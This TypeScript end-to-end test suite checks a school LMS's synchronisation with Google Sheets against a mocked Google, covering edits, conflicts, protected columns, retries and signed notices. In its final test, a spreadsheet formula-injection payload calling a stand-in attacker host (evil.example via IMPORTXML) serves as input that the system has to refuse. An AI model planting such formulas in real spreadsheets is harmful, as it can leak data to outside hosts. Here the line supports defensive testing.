/**
 * Google Workspace integration, stage 3 — spreadsheet ↔ LMS synchronisation (mocked Google, dummy data), through the
 * real routes and services. Every editing scenario of the owner's instruction: single and bulk edits, pasting, sorting
 * and moving rows, repeated events, conflicts, invalid values, protected columns, unauthorised editors, deleted and
 * added rows, Google and database failures with retry, change detection, the Apps Script notice, reconciliation.
 */
import { randomUUID } from 'node:crypto';

import { CampSelectionService } from '../src/google-workspace/camp-selection.service.js';
import { GoogleClient } from '../src/google-workspace/google-client.js';
import { SheetSyncService } from '../src/google-workspace/sheet-sync.service.js';
import { SheetWriterService } from '../src/google-workspace/sheet-writer.service.js';
import { noticeSignature } from '../src/google-workspace/sync-rules.js';
import { FakeGoogle } from '../src/google-workspace/testing/fake-google.js';
import { bearer, createTestApp, login, PDF, type TestContext } from './helpers.js';

const minutes = (m: number) => new Date(Date.now() + m * 60_000).toISOString();
const GW = '/api/v1/admin/google-workspace';
const SECRET = 'n'.repeat(48);

describe('Google Workspace — synchronisation (e2e, mocked Google)', () => {
  let ctx: TestContext;
  let fake: FakeGoogle;
  let sync: SheetSyncService;
  let sa: string, admin: string, student: string;
  let testId: string, sheetId: string, sid: string;
  const ids: Record<string, string> = {};   // student id → submission id
  const http = () => ctx.http();
  const p = () => ctx.prisma;
  const status = async (req: any) => { const r = await req; return [r.status, r.body?.code ?? null]; };
  const header = () => fake.grid(sid)[0] as string[];
  const col = (h: string) => header().indexOf(h);
  const row = (studentId: string) => fake.rowOf(sid, ids[studentId]);
  const cell = (studentId: string, h: string) => fake.grid(sid)[row(studentId)][col(h)];
  const edit = (studentId: string, h: string, v: string | number) => fake.userEdit(sid, row(studentId), col(h), v);
  const runSync = async () => (await http().post(`${GW}/sheets/${sheetId}/sync`).set(bearer(sa)).expect(200)).body;
  const camp = (studentId: string) => p().submissionCampSelection.findUnique({ where: { submissionId: ids[studentId] } });
  const changes = async (where: object = {}) => p().googleSyncChange.findMany({ where: { sheetId, ...where }, orderBy: { createdAt: 'asc' } });

  beforeAll(async () => {
    process.env.GOOGLE_WORKSPACE_ENABLED = 'true';
    ctx = await createTestApp();
    fake = new FakeGoogle();
    fake.addSharedDrive('drive-test', 'ROF Test Drive');
    ctx.app.get(GoogleClient).useForTests(fake);
    sync = ctx.app.get(SheetSyncService);
    const maths = (await p().discipline.findUniqueOrThrow({ where: { code: 'MATHEMATICS' } })).id;
    const hash = (await p().user.findUniqueOrThrow({ where: { id: ctx.ids.admin } })).passwordHash;
    await p().user.create({ data: { username: 'gs.sa', firstName: 'Super', lastName: 'Admin', email: 'gs.sa@test.local', role: 'SUPER_ADMIN', passwordHash: hash, activatedAt: new Date() } });
    sa = await login(ctx, 'gs.sa');
    admin = await login(ctx, 'admin');
    student = await login(ctx, 'student.j');
    const res = await http().post('/api/v1/admin/tests').set(bearer(admin)).send({
      title: 'Mathematics Round 3', subjectId: maths, division: 'ALL', answerFormat: 'BOTH', opensAt: minutes(-60), closesAt: minutes(120), maxMarks: 20,
      questions: [{ prompt: 'Q1', maxMarks: 10 }, { prompt: 'Q2', maxMarks: 10 }],
    }).expect(201);
    testId = res.body.id;
    await http().put(`/api/v1/admin/tests/${testId}/files/marking-guide`).set(bearer(admin)).attach('file', PDF, 'guide.pdf').expect(200);
    await http().post(`/api/v1/admin/tests/${testId}/publish`).set(bearer(admin)).expect(200);
    for (const [u, idKey] of [['student.j', 'studentJunior'], ['student.j2', 'studentJunior2'], ['student.s', 'studentSenior']] as const) {
      const t = await login(ctx, u);
      await http().post(`/api/v1/me/tests/${testId}/submission`).set(bearer(t)).send({ clientKey: randomUUID(), typedAnswer: 'answers' }).expect(201);
      const sub = await p().testSubmission.findUniqueOrThrow({ where: { testId_studentId: { testId, studentId: ctx.ids[idKey] } } });
      ids[ctx.ids[idKey]] = sub.id;
    }
    await http().put(`${GW}/connection`).set(bearer(sa)).send({ sharedDriveId: 'drive-test' }).expect(200);
    sheetId = (await http().post(`${GW}/sheets`).set(bearer(sa)).send({ testId, year: 2026, roundLabel: 'Round 3' }).expect(202)).body.id;
    await ctx.app.get(SheetWriterService).idle();
    sid = (await p().googleSheet.findUniqueOrThrow({ where: { id: sheetId } })).spreadsheetId!;
  }, 180_000);

  afterAll(async () => {
    delete process.env.GOOGLE_WORKSPACE_ENABLED;
    delete process.env.GOOGLE_SHEETS_NOTIFY_SECRET;
    ctx?.app.get(GoogleClient).useForTests(null);
    await ctx?.app.close();
  });

  it('Super Administrators only (sync routes); nothing changes when nothing was edited', async () => {
    expect((await http().post(`${GW}/sheets/${sheetId}/sync`).set(bearer(admin))).status).toBe(403);
    const r = await runSync();
    expect(r).toMatchObject({ status: 'SUCCEEDED', rowsRead: 3, changesSeen: 0, applied: 0, lmsUpdates: 0 });
  });

  it('a camp status edit is saved in the LMS (canonical label, selection date, who: unverified, audited)', async () => {
    const J = ctx.ids.studentJunior;
    edit(J, 'Camp status', 'selected for camp');
    const r = await runSync();
    expect(r).toMatchObject({ applied: 1, rejected: 0, conflicts: 0 });
    const c = await camp(J);
    expect(c).toMatchObject({ status: 'SELECTED', version: 1, updatedVia: 'GOOGLE_SHEET', updatedByLabel: 'Google Sheets editor (identity not verified)' });
    expect(c!.selectionDate).toBeTruthy();
    expect(cell(J, 'Camp status')).toBe('Selected for camp');
    expect(cell(J, 'Selection date')).toBe(c!.selectionDate!.toISOString().slice(0, 10));
    expect(String(cell(J, 'Sync status'))).toContain('Camp status: saved in the LMS.');
    expect(await p().auditLog.count({ where: { action: 'CAMP_SELECTION_CHANGED', entityId: ids[J] } })).toBe(1);
    const [ch] = await changes({ columnKey: 'campStatus' });
    expect(ch).toMatchObject({ outcome: 'APPLIED', sheetValue: 'selected for camp', baselineValue: 'Not assessed', submissionId: ids[J], editorLabel: 'Google Sheets editor (identity not verified)' });
  });

  it('remarks and selection remarks; camp selection never touches marks or flags', async () => {
    const J = ctx.ids.studentJunior;
    const before = await p().testSubmission.findUniqueOrThrow({ where: { id: ids[J] }, select: { finalMarkingId: true, status: true } });
    edit(J, 'Remarks', 'Strong geometry');
    edit(J, 'Selection remarks', 'Top 10 in the region');
    expect(await runSync()).toMatchObject({ applied: 2 });
    expect(await camp(J)).toMatchObject({ remarks: 'Strong geometry', selectionRemarks: 'Top 10 in the region', version: 2 });
    expect(await p().testSubmission.findUniqueOrThrow({ where: { id: ids[J] }, select: { finalMarkingId: true, status: true } })).toEqual(before);
    expect(await p().submissionFlag.count()).toBe(0);
  });

  it('sorting and moving rows: edits still reach the right student (rows are matched by id, never by row number)', async () => {
    fake.userSort(sid, col('Student name'), true);
    fake.userSort(sid, col('Student ID'));
    const J2 = ctx.ids.studentJunior2, S = ctx.ids.studentSenior;
    edit(J2, 'Camp status', 'Recommended for camp');
    edit(S, 'Camp status', 'Not selected');
    expect(await runSync()).toMatchObject({ applied: 2 });
    expect((await camp(J2))!.status).toBe('RECOMMENDED');
    expect((await camp(S))!.status).toBe('NOT_SELECTED');
    expect((await camp(ctx.ids.studentJunior))!.status).toBe('SELECTED');
  });

  it('a pasted block of several rows is applied row by row in one run', async () => {
    const r0 = Math.min(row(ctx.ids.studentJunior), row(ctx.ids.studentJunior2), row(ctx.ids.studentSenior));
    fake.userPaste(sid, r0, col('Remarks'), [['Pasted A'], ['Pasted B'], ['Pasted C']]);
    expect(await runSync()).toMatchObject({ applied: 3 });
    const remarks = await p().submissionCampSelection.findMany({ where: { submissionId: { in: Object.values(ids) } }, select: { remarks: true } });
    expect(remarks.map((x) => x.remarks).sort()).toEqual(['Pasted A', 'Pasted B', 'Pasted C']);
  });

  it('an invalid value is refused and the cell restored; typing it again is not recorded twice', async () => {
    const S = ctx.ids.studentSenior;
    edit(S, 'Camp status', 'maybe');
    expect(await runSync()).toMatchObject({ applied: 0, rejected: 1 });
    expect(cell(S, 'Camp status')).toBe('Not selected');
    expect(String(cell(S, 'Sync status'))).toContain('Camp status must be one of');
    edit(S, 'Camp status', 'maybe');
    expect(await runSync()).toMatchObject({ changesSeen: 0 });
    expect(cell(S, 'Camp status')).toBe('Not selected');
    expect(await changes({ columnKey: 'campStatus', outcome: 'REJECTED' })).toHaveLength(1);
  });

  it('protected columns are reverted with the reason; a student detail is only proposed; a mark of a question still in marking is refused', async () => {
    const S = ctx.ids.studentSenior;
    const total = cell(S, 'Total marks'), name = cell(S, 'Student name'), sidCell = cell(S, 'Student ID');
    edit(S, 'Total marks', 99);
    edit(S, 'Student ID', 'someone-else');
    edit(S, 'Q1 (max 10)', 8);
    edit(S, 'Student name', 'Changed Name');
    const r = await runSync();
    expect(r).toMatchObject({ applied: 0, rejected: 3, proposed: 1 });
    expect([cell(S, 'Total marks'), cell(S, 'Student ID'), cell(S, 'Q1 (max 10)'), cell(S, 'Student name')]).toEqual([total, sidCell, '—', name]);
    expect((await p().user.findUniqueOrThrow({ where: { id: S } })).lastName).not.toBe('Name');
    const reverted = await changes({ outcome: 'REVERTED' });
    expect(reverted.map((c) => c.columnKey).sort()).toEqual(['studentId', 'total']);
    // Stage 5: a student detail is a proposal for an Administrator, never applied from the sheet.
    expect((await changes({ columnKey: 'studentName' }))[0].outcome).toBe('PROPOSED');
    // Stage 4: a mark edit is a request — refused here because Q1 has no approved mark yet (still in marking).
    const [q1] = await changes({ columnKey: 'q1' });
    expect([q1.outcome, q1.message]).toEqual(['REJECTED', 'Q1 has no approved mark yet (it is still being marked or reviewed); change it through marking, not the spreadsheet.']);
  });

  it('the same event twice (two notices, a repeated run) is processed once', async () => {
    const J2 = ctx.ids.studentJunior2;
    edit(J2, 'Remarks', 'Once only');
    await Promise.all([sync.syncSheet(sheetId, 'NOTICE'), sync.syncSheet(sheetId, 'NOTICE')]);   // the lease admits one
    await runSync();
    const c = await camp(J2);
    expect(c!.remarks).toBe('Once only');
    expect(await changes({ columnKey: 'remarks', sheetValue: 'Once only' })).toHaveLength(1);
    expect(await p().auditLog.count({ where: { action: 'CAMP_SELECTION_CHANGED', entityId: ids[J2], metadata: { path: ['to'], equals: 'Once only' } } })).toBe(1);
  });

  it('an LMS change reaches the spreadsheet; the same cell changed on both sides is a CONFLICT (LMS kept), then resolved', async () => {
    const S = ctx.ids.studentSenior;
    // LMS only → written to the sheet.
    const v = (await camp(S))!.version;
    await http().put(`/api/v1/admin/camp-selection/${ids[S]}`).set(bearer(admin)).send({ status: 'SUSPECTED_CANDIDATE', expectedVersion: v }).expect(200);
    expect((await p().googleSheet.findUniqueOrThrow({ where: { id: sheetId } })).dirtyAt).not.toBeNull();
    expect(await runSync()).toMatchObject({ lmsUpdates: 1 });
    expect(cell(S, 'Camp status')).toBe('Suspected candidate');
    // A stale LMS edit is refused (version check).
    expect(await status(http().put(`/api/v1/admin/camp-selection/${ids[S]}`).set(bearer(admin)).send({ status: 'CONFIRMED', expectedVersion: v }))).toEqual([409, 'CAMP_SELECTION_CHANGED_CONCURRENTLY']);
    // Both sides.
    await http().put(`/api/v1/admin/camp-selection/${ids[S]}`).set(bearer(admin)).send({ status: 'RECOMMENDED' }).expect(200);
    edit(S, 'Camp status', 'Not selected');
    expect(await runSync()).toMatchObject({ conflicts: 1, applied: 0 });
    expect((await camp(S))!.status).toBe('RECOMMENDED');
    expect(cell(S, 'Camp status')).toBe('Recommended for camp');
    expect(String(cell(S, 'Sync status'))).toContain('CONFLICT');
    const o = (await http().get(GW).set(bearer(sa)).expect(200)).body.totals;
    expect(o.openConflicts).toBe(1);
    const list = (await http().get(`${GW}/sync/changes?outcome=CONFLICT&sheetId=${sheetId}`).set(bearer(sa)).expect(200)).body.data;
    expect(list).toHaveLength(1);
    expect(list[0]).toMatchObject({ column: 'campStatus', sheetValue: 'Not selected', lmsValue: 'Recommended for camp', student: 'student.s Test' });
    await http().post(`${GW}/sync/changes/${list[0].id}/resolve`).set(bearer(sa)).send({ action: 'APPLY_SHEET', note: 'Agreed by the camp team' }).expect(200);
    expect((await camp(S))!.status).toBe('NOT_SELECTED');
    await runSync();
    expect(cell(S, 'Camp status')).toBe('Not selected');
    expect(await status(http().post(`${GW}/sync/changes/${list[0].id}/resolve`).set(bearer(sa)).send({ action: 'KEEP_LMS' }))).toEqual([409, 'SYNC_CHANGE_NOT_OPEN']);
  });

  it('a version-checked write refuses a stale reader (two writers at once never overwrite silently)', async () => {
    const svc = ctx.app.get(CampSelectionService);
    const S = ctx.ids.studentSenior;
    const v = (await camp(S))!.version;
    const actor = { userId: null, role: 'GOOGLE_SHEET', via: 'GOOGLE_SHEET' as const, label: 'test' };
    const [a, b] = await Promise.all([svc.apply(ids[S], { remarks: 'Writer A' }, v, actor), svc.apply(ids[S], { remarks: 'Writer B' }, v, actor)]);
    expect([a.outcome, b.outcome].sort()).toEqual(['APPLIED', 'CONFLICT']);
    await runSync();
  });

  it('a deleted row is restored (never a deleted student or paper); a typed-in row without an id creates nothing', async () => {
    const J2 = ctx.ids.studentJunior2;
    const users = await p().user.count();
    fake.userDeleteRow(sid, row(J2));
    fake.userAppendRow(sid, ['', '', 'New Person', '123456', 'Some School', 'S3', 'Female']);
    const r = await runSync();
    expect(r.rejected).toBeGreaterThanOrEqual(2);
    expect(row(J2)).toBeGreaterThan(0);
    expect(cell(J2, 'Remarks')).toBe('Once only');
    expect(await p().testSubmission.count({ where: { id: ids[J2] } })).toBe(1);
    expect(await p().user.count()).toBe(users);
    expect(await changes({ columnGroup: 'NEW_ROW' })).toHaveLength(1);
  });

  it('Google unavailable: the run fails, the spreadsheet stays dirty and is retried with backoff; then the edit is applied', async () => {
    const J = ctx.ids.studentJunior;
    edit(J, 'Remarks', 'After the outage');
    fake.failNext('getValues', 503, 10);
    const r = await sync.syncSheet(sheetId, 'CHANGES');
    expect(r!.status).toBe('FAILED');
    let s = await p().googleSheet.findUniqueOrThrow({ where: { id: sheetId } });
    expect([s.syncFailures, s.dirtyAt !== null, s.nextSyncAt!.getTime() > Date.now()]).toEqual([1, true, true]);
    expect((await http().get(GW).set(bearer(sa)).expect(200)).body.totals.lastFailedSync.error).toContain('Injected 503');
    expect(await sync.syncDue()).toBe(0);                      // not due yet
    (fake as any).failures = [];
    await p().googleSheet.update({ where: { id: sheetId }, data: { nextSyncAt: new Date(Date.now() - 1000) } });
    expect(await sync.syncDue()).toBe(1);
    s = await p().googleSheet.findUniqueOrThrow({ where: { id: sheetId } });
    expect([s.syncFailures, s.dirtyAt, s.lastSyncError]).toEqual([0, null, null]);
    expect((await camp(J))!.remarks).toBe('After the outage');
  });

  it('the database fails for one edit: recorded FAILED and retried on the next run (same record)', async () => {
    const svc = ctx.app.get(CampSelectionService);
    const J = ctx.ids.studentJunior;
    edit(J, 'Remarks', 'Database retry');
    const spy = vi.spyOn(svc, 'apply').mockRejectedValueOnce(new Error('connection lost'));
    const r1 = await sync.syncSheet(sheetId, 'CHANGES');
    expect(r1).toMatchObject({ status: 'PARTIAL', failed: 1 });
    const [failed] = await changes({ sheetValue: 'Database retry' });
    expect(failed).toMatchObject({ outcome: 'FAILED', attempts: 1 });
    expect(String(cell(J, 'Sync status'))).toContain('will be retried');
    spy.mockRestore();
    const r2 = await sync.syncSheet(sheetId, 'CHANGES');
    expect(r2).toMatchObject({ status: 'SUCCEEDED', applied: 1 });
    const after = await changes({ sheetValue: 'Database retry' });
    expect(after).toHaveLength(1);
    expect(after[0].outcome).toBe('APPLIED');
    expect((await camp(J))!.remarks).toBe('Database retry');
  });

  it('change detection: the Drive change list marks the edited spreadsheet dirty; the worker synchronises it', async () => {
    await sync.pollChanges();
    await sync.syncDue();
    const S = ctx.ids.studentSenior;
    edit(S, 'Remarks', 'Seen by the change list');
    expect(await sync.pollChanges()).toBe(1);
    expect(await sync.syncDue()).toBe(1);
    expect((await camp(S))!.remarks).toBe('Seen by the change list');
  });

  it('Apps Script notice: off without a secret; signature, expiry and replay checked; a single ROF editor is identified, others are not', async () => {
    const N = '/api/v1/integrations/google-sheets/notice';
    const body = (o: Partial<{ timestamp: string; nonce: string; editor: string; spreadsheetId: string }> = {}) => {
      const n = { spreadsheetId: sid, timestamp: String(Math.floor(Date.now() / 1000)), nonce: randomUUID(), editor: '', ...o };
      return { ...n, signature: noticeSignature(SECRET, n) };
    };
    expect(await status(http().post(N).send(body()))).toEqual([404, 'FEATURE_DISABLED']);
    process.env.GOOGLE_SHEETS_NOTIFY_SECRET = SECRET;
    expect(await status(http().post(N).send({ ...body(), signature: 'a'.repeat(64) }))).toEqual([401, 'NOTICE_SIGNATURE_INVALID']);
    const old = body({ timestamp: String(Math.floor(Date.now() / 1000) - 3600) });
    expect(await status(http().post(N).send(old))).toEqual([401, 'NOTICE_SIGNATURE_INVALID']);
    // A verified ROF editor.
    const J2 = ctx.ids.studentJunior2;
    edit(J2, 'Remarks', 'From a ROF account');
    const ok = body({ editor: 'Camp.Lead@rwandaolympiadfoundation.org' });
    await http().post(N).send(ok).expect(202);
    await http().post(N).send(ok).expect(202);                 // replay: no second hint
    expect(await p().googleEditorHint.count({ where: { spreadsheetId: sid } })).toBe(1);
    expect((await p().googleSheet.findUniqueOrThrow({ where: { id: sheetId } })).dirtyAt).not.toBeNull();
    await sync.syncDue();
    expect((await camp(J2))!.updatedByLabel).toBe('camp.lead@rwandaolympiadfoundation.org');
    expect((await changes({ sheetValue: 'From a ROF account' }))[0].editorLabel).toBe('camp.lead@rwandaolympiadfoundation.org');
    // An outside account Google reports is never treated as verified.
    edit(J2, 'Remarks', 'From a personal account');
    await http().post(N).send(body({ editor: 'someone@gmail.com' })).expect(202);
    await sync.syncDue();
    expect((await camp(J2))!.updatedByLabel).toBe('Google Sheets editor (identity not verified)');
    // An unknown spreadsheet: accepted, nothing revealed, nothing done.
    await http().post(N).send(body({ spreadsheetId: 'unknown-spreadsheet' })).expect(202);
  });

  it('a verified editor who is a collaborator may only edit their column groups', async () => {
    await http().post(`${GW}/sheets/${sheetId}/collaborators`).set(bearer(sa)).send({ email: 'marker@rwandaolympiadfoundation.org', role: 'EDITOR', groups: ['MARKS'], notify: false }).expect(201);
    const S = ctx.ids.studentSenior;
    edit(S, 'Camp status', 'Confirmed attendance');
    const n = { spreadsheetId: sid, timestamp: String(Math.floor(Date.now() / 1000)), nonce: randomUUID(), editor: 'marker@rwandaolympiadfoundation.org' };
    await http().post('/api/v1/integrations/google-sheets/notice').send({ ...n, signature: noticeSignature(SECRET, n) }).expect(202);
    expect(await runSync()).toMatchObject({ rejected: 1, applied: 0 });
    expect((await camp(S))!.status).toBe('NOT_SELECTED');
    expect((await changes({ sheetValue: 'Confirmed attendance' }))[0].message).toContain('may not edit camp columns');
  });

  it('columns switched off and paused spreadsheets are not synchronised', async () => {
    await http().put(`${GW}/sheets/${sheetId}/columns`).set(bearer(sa)).send({ REMARKS: false }).expect(200);
    const S = ctx.ids.studentSenior;
    edit(S, 'Remarks', 'Switched off');
    expect(await runSync()).toMatchObject({ applied: 0, rejected: 1 });
    expect(cell(S, 'Remarks')).toBe('Seen by the change list');
    await http().put(`${GW}/sheets/${sheetId}/columns`).set(bearer(sa)).send({ REMARKS: true }).expect(200);
    await http().patch(`${GW}/sheets/${sheetId}/status`).set(bearer(sa)).send({ status: 'PAUSED' }).expect(200);
    expect(await status(http().post(`${GW}/sheets/${sheetId}/sync`).set(bearer(sa)))).toEqual([409, 'SHEET_NOT_READY']);
    await http().patch(`${GW}/sheets/${sheetId}/status`).set(bearer(sa)).send({ status: 'ACTIVE' }).expect(200);
  });

  it('a changed header row stops the run with the reason (nothing is guessed)', async () => {
    const h = header()[col('Remarks')];
    fake.userEdit(sid, 0, col('Remarks'), 'My remarks');
    const r = await runSync();
    expect(r.status).toBe('FAILED');
    expect(r.error).toContain('header row');
    fake.userEdit(sid, 0, col('My remarks'), h);
    expect((await runSync()).status).toBe('SUCCEEDED');
  });

  it('regenerating reads unsynchronised edits first, so nothing typed is lost', async () => {
    const J = ctx.ids.studentJunior;
    edit(J, 'Remarks', 'Typed before regenerate');
    await http().post(`${GW}/sheets/${sheetId}/regenerate`).set(bearer(sa)).expect(202);
    await ctx.app.get(SheetWriterService).idle();
    expect((await camp(J))!.remarks).toBe('Typed before regenerate');
    expect(cell(J, 'Remarks')).toBe('Typed before regenerate');
  });

  it('reconcile every spreadsheet; runs and changes are listed; camp selection in the LMS for staff in scope only', async () => {
    await http().post(`${GW}/sync/reconcile`).set(bearer(sa)).expect(202);
    await sync.idle();
    const conn = await p().googleWorkspaceConnection.findUniqueOrThrow({ where: { id: 'default' } });
    expect(conn.lastReconciledAt).not.toBeNull();
    const runs = (await http().get(`${GW}/sync/runs?sheetId=${sheetId}&limit=5`).set(bearer(sa)).expect(200)).body;
    expect(runs[0]).toMatchObject({ trigger: 'RECONCILE', status: 'SUCCEEDED' });
    const page = (await http().get(`${GW}/sync/changes?sheetId=${sheetId}&limit=5&page=1`).set(bearer(sa)).expect(200)).body;
    expect(page.meta.total).toBeGreaterThan(5);
    const view = (await http().get(`/api/v1/admin/camp-selection/${ids[ctx.ids.studentJunior]}`).set(bearer(admin)).expect(200)).body;
    expect(view).toMatchObject({ status: 'SELECTED', statusLabel: 'Selected for camp' });
    expect(view.history.length).toBeGreaterThan(3);
    expect((await http().get(`/api/v1/admin/camp-selection/${ids[ctx.ids.studentJunior]}`).set(bearer(student))).status).toBe(403);
  });

  it('integration review fixes: formulas refused, editor hints of other spreadsheets kept, an expired change position recovers, changed questions do not stop the other columns', async () => {
    const S = ctx.ids.studentSenior;
    // A formula typed into a text column is refused (never stored, never left live).
    edit(S, 'Remarks', '=IMPORTXML("http://evil.example","//a")');
    expect(await runSync()).toMatchObject({ rejected: 1, applied: 0 });
    expect((await camp(S))!.remarks).not.toContain('IMPORTXML');
    expect(String(cell(S, 'Sync status'))).toContain('Formulas are not accepted');
    // A run consumes only its own spreadsheet's editor hints.
    await p().googleEditorHint.create({ data: { spreadsheetId: 'another-spreadsheet', email: 'x@rwandaolympiadfoundation.org', receivedAt: new Date(Date.now() - 60_000) } });
    await runSync();
    expect(await p().googleEditorHint.count({ where: { spreadsheetId: 'another-spreadsheet' } })).toBe(1);
    // Authentication, permission and not-found errors are real failures: they surface, the stored position is kept and
    // nothing is marked (never mistaken for a stale position).
    await p().googleSheet.update({ where: { id: sheetId }, data: { dirtyAt: null } });
    const tokenBefore = (await p().googleWorkspaceConnection.findUniqueOrThrow({ where: { id: 'default' } })).changesPageToken;
    for (const [code, reason] of [[401, 'authError'], [403, 'insufficientFilePermissions'], [404, 'notFound'], [400, 'badRequest']] as const) {
      fake.failNext('listChanges', code, 1, reason);
      await expect(sync.pollChanges()).rejects.toMatchObject({ status: code, reason });
      expect((await p().googleWorkspaceConnection.findUniqueOrThrow({ where: { id: 'default' } })).changesPageToken).toBe(tokenBefore);
      expect((await p().googleSheet.findUniqueOrThrow({ where: { id: sheetId } })).dirtyAt).toBeNull();
    }
    // Only a page token Google refuses as invalid or expired restarts from now and marks every active spreadsheet.
    fake.failNext('listChanges', 400, 1, 'invalid', 'pageToken');
    expect(await sync.pollChanges()).toBeGreaterThanOrEqual(1);
    expect((await p().googleWorkspaceConnection.findUniqueOrThrow({ where: { id: 'default' } })).changesPageToken).not.toBe(tokenBefore);
    expect((await p().googleSheet.findUniqueOrThrow({ where: { id: sheetId } })).dirtyAt).not.toBeNull();
    // The questions no longer match the spreadsheet (an Administrator test correction; simulated through the stored
    // layout, since a database trigger freezes questions once students submitted): mark columns are left alone, every
    // other column keeps synchronising.
    const before = await p().googleSheet.findUniqueOrThrow({ where: { id: sheetId } });
    const stale = (before.layout as any[]).map((c) => (c.key === 'q1' ? { ...c, maxMarks: 99 } : c));
    await p().googleSheet.update({ where: { id: sheetId }, data: { layout: stale } });
    edit(S, 'Q1 (max 10)', 3);
    edit(S, 'Remarks', 'Still saved');
    const r = await runSync();
    expect(r.status).toBe('SUCCEEDED');
    expect((await camp(S))!.remarks).toBe('Still saved');
    expect(cell(S, 'Q1 (max 10)')).toBe(3);                                   // neither read nor overwritten
    expect(await p().googleSyncChange.count({ where: { sheetId, columnKey: 'q1', sheetValue: '3' } })).toBe(0);
    expect((await p().googleSheet.findUniqueOrThrow({ where: { id: sheetId } })).lastError).toContain('questions changed');
    await p().googleSheet.update({ where: { id: sheetId }, data: { layout: before.layout as any, lastError: null } });
    edit(S, 'Q1 (max 10)', '—');
  });

});
